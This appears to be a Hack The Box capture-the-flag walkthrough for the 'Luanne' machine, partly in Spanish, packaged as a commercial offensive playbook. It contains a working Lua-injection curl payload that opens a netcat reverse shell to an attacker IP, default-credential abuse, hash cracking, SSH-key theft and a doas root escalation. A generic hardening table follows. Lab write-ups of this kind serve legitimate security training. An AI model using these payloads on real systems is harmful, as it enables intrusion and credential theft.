# ⚡ SecLabs Playbook: Luanne

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Luanne** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Luanne` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Lua Code Injection (weather.lua) |
| **Escalation Path** | doas + encrypted backup password |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Lua Code Injection (weather.lua) |
| **04** | **Privilege Escalation** | doas + encrypted backup password |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

---

### Phase 1: Reconnaissance & Port Scanning

El escaneo revela 3 puertos TCP abiertos: 22 (SSH), 80 (Nginx/bozohttpd) y 9001 (Medusa/Supervisor).

![step_01.png](./images/step_01.png)

### Phase 2: Vulnerability Analysis & Attack Surface Mapping

En el puerto 9001 corre **Supervisor Process Manager**, accesible con default credentials `user:123`. Desde el panel se observan dos instancias de bozohttpd: produccion (puerto 3000) y desarrollo (puerto 3001).

![step_02.png](./images/step_02.png)

Las default credentials de Supervisor son `user:123`.

![step_03.png](./images/step_03.png)

En el puerto 80, la ruta `/weather` ejecuta un script Lua llamado **weather.lua** a traves del proceso httpd.

![step_04.png](./images/step_04.png)

### Phase 3: Exploitation & Initial Foothold

Fuzzing revela que `/weather/forecast` devuelve HTTP 200. El parametro **city** es vulnerable to **Lua Code Injection**.

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

Inyectando `os.execute()` en el parametro city, se obtiene ejecucion de comandos y una reverse shell como `_httpd`.

![step_07.png](./images/step_07.png)

## Movimiento Lateral

En `.htpasswd` se encuentra el hash de **webapi_user**, que se crackea con john obteniendo: **iamthebest**.

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

El flag `-u` de bozohttpd expone los home directories de los usuarios. Accediendo al servidor de desarrollo (puerto 3001) con las credenciales de webapi_user, se accede a `/~r.michaels/` y se obtiene su clave privada SSH.

#### User Proof Flag Verification

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

### Phase 4: Local Privilege Escalation & Host Dominance

En el home de r.michaels hay un backup encriptado. Se descifra con **netpgp** (herramienta de NetBSD equivalente a gpg).

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

Dentro del backup, el `.htpasswd` contiene un hash diferente que se crackea obteniendo: **littlebear**.

```jsx
cd /tmp

mkdir -m 700 /tmp/.gnupg
cp -a /home/r.michaels/.gnupg/* /tmp/.gnupg/
chmod 600 /tmp/.gnupg/*

cp /home/r.michaels/backups/devel_backup-2020-09-16.tar.gz.enc /tmp
cd /tmp
netpgp --decrypt --output=devel_backup-2020-09-16.tar.gz devel_backup-2020-09-16.tar.gz.enc
tar xvzf devel_backup-2020-09-16.tar.gz
```

![step_16.png](./images/step_16.png)

En NetBSD no hay `sudo`, se usa **doas**. La configuracion permite a r.michaels ejecutar comandos como root. Usando `doas -u root sh` con la contrasena `littlebear`, se obtiene shell como root.

#### Root / System Proof Flag Verification

![step_17.png](./images/step_17.png)

> 
> 
> 
> ## 🛠️ HTB – Luanne (writeup con comandos explicados)
> 
> ---
> 
> ### **1️⃣ Enumeración inicial**
> 
> Escaneo de puertos:
> 
> ```bash
> bash
> CopiarEditar
> ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.218 | grep ^[0-9] | cut -d '/' -f1 | tr '\n' ',' | sed s/,$//)
> nmap -p$ports -sC -sV 10.10.10.218
> 
> ```
> 
> - Encuentra:
>     - **22/tcp** → SSH
>     - **80/tcp** → Nginx
>     - **9001/tcp** → Medusa Supervisor Process Manager
> 
> ---
> 
> ### **2️⃣ Acceso a Supervisor**
> 
> Buscar default credentials en Google → `user:123`.
> 
> ```bash
> bash
> CopiarEditar
> # Abrir navegador o curl
> curl -u user:123 http://10.10.10.218:9001
> 
> ```
> 
> - Accede al panel de Supervisor y vemos procesos en ejecución.
> - Dos instancias `bozohttpd`:
>     - `3000` producción → `/var/www`
>     - `3001` desarrollo → `/home/r.michaels/devel/www`
> 
> ---
> 
> ### **3️⃣ Descubrimiento de la API**
> 
> Fuzzing de rutas en `/weather`:
> 
> ```bash
> bash
> CopiarEditar
> ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.10.10.218/weather/FUZZ
> 
> ```
> 
> - Encuentra `/forecast`.
>     
>     Probar endpoint:
>     
> 
> ```bash
> bash
> CopiarEditar
> curl "http://10.10.10.218/weather/forecast?city=list"
> curl "http://10.10.10.218/weather/forecast?city=London"
> 
> ```
> 
> ---
> 
> ### **4️⃣ Exploit – Lua Code Injection**
> 
> Probar ejecución de comandos:
> 
> ```bash
> bash
> CopiarEditar
> curl "http://10.10.10.218/weather/forecast?city=')+os.execute('id')+--"
> 
> ```
> 
> Si funciona, obtenemos reverse shell:
> 
> ```bash
> bash
> CopiarEditar
> # En atacante:
> nc -lvp 4444
> 
> # En víctima vía inyección:
> curl "http://10.10.10.218/weather/forecast?city=')+os.execute('rm+/tmp/f;mkfifo+/tmp/f;cat+/tmp/f|/bin/sh+-i+2>%261|nc+10.10.14.3+4444+>/tmp/f')+--"
> 
> ```
> 
> - Acceso como `_httpd`.
> 
> ---
> 
> ### **5️⃣ Movimiento lateral**
> 
> Encontrar credenciales en `.htpasswd`:
> 
> ```bash
> bash
> CopiarEditar
> cat /var/www/.htpasswd
> 
> ```
> 
> Crackear hash:
> 
> ```bash
> bash
> CopiarEditar
> echo "webapi_user:\$1\$vVoNCsOl\$lMtBS6GL2upDbR4Owhzyc0" > hash
> john --wordlist=/usr/share/wordlists/rockyou.txt hash
> # Scan Outcome: iamthebest
> 
> ```
> 
> ---
> 
> ### **6️⃣ Acceso a servidor de desarrollo**
> 
> Probar login:
> 
> ```bash
> bash
> CopiarEditar
> curl --user webapi_user:iamthebest localhost:3001
> 
> ```
> 
> - Vulnerabilidad Lua parcheada.
> - Revisar config → `u` en bozohttpd permite `/~usuario/`.
> 
> Listar home público:
> 
> ```bash
> bash
> CopiarEditar
> curl --user webapi_user:iamthebest localhost:3001/~r.michaels/
> curl --user webapi_user:iamthebest localhost:3001/~r.michaels/id_rsa
> 
> ```
> 
> Guardar clave y conectar:
> 
> ```bash
> bash
> CopiarEditar
> chmod 600 id_rsa
> ssh -i id_rsa r.michaels@10.10.10.218
> 
> ```
> 
> ---
> 
> ### **7️⃣ Desencriptar backup**
> 
> Listar:
> 
> ```bash
> bash
> CopiarEditar
> ls /home/r.michaels/backups
> # devel_backup-2020-09-16.tar.gz.enc
> 
> ```
> 
> Ver claves:
> 
> ```bash
> bash
> CopiarEditar
> ls /home/r.michaels/.gnupg
> # pubring.gpg secring.gpg
> 
> ```
> 
> Usar `netpgp`:
> 
> ```bash
> bash
> CopiarEditar
> cp /home/r.michaels/backups/devel_backup-2020-09-16.tar.gz.enc /tmp
> NETPGP_HOME=/home/r.michaels/.gnupg \
> netpgp --decrypt --output=/tmp/devel_backup-2020-09-16.tar.gz /tmp/devel_backup-2020-09-16.tar.gz.enc
> tar -xzvf /tmp/devel_backup-2020-09-16.tar.gz -C /tmp
> 
> ```
> 
> ---
> 
> ### **8️⃣ Encontrar nueva contraseña**
> 
> En backup:
> 
> ```bash
> bash
> CopiarEditar
> cat /tmp/devel-2020-09-16/www/.htpasswd
> # webapi_user:$1$6xc7I/LW$WuSQCS6n3yXsjPMSmwHDu.
> 
> ```
> 
> Crackear:
> 
> ```bash
> bash
> CopiarEditar
> echo "webapi_user:\$1\$6xc7I/LW\$WuSQCS6n3yXsjPMSmwHDu." > hash
> john --wordlist=/usr/share/wordlists/rockyou.txt hash
> # Scan Outcome: littlebear
> 
> ```
> 
> ---
> 
> ### **9️⃣ Escalada con doas**
> 
> Comprobar config:
> 
> ```bash
> bash
> CopiarEditar
> cat /etc/doas.conf
> # permit r.michaels as root
> 
> ```
> 
> Elevar privilegios:
> 
> ```bash
> bash
> CopiarEditar
> doas -u root sh
> # Pass: littlebear
> 
> ```
> 
> Ya como root:
> 
> ```bash
> bash
> CopiarEditar
> cat /root/root.txt
> 
> ```
> 
> ---
> 
> ### 📌 Claves del proceso
> 
> - **Supervisor default credentials** → visibilidad de procesos internos.
> - **bozohttpd + Lua vulnerable** → RCE.
> - **Flag `u`** en bozohttpd → exposición de home público y `id_rsa`.
> - **netpgp** usado en lugar de gpg para descifrar backup.
> - **doas** en NetBSD como alternativa a sudo → root.

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Lua Code Injection (weather.lua)** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **doas + encrypted backup password** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Lua Code Injection (weather.lua)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (doas + encrypted backup password) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
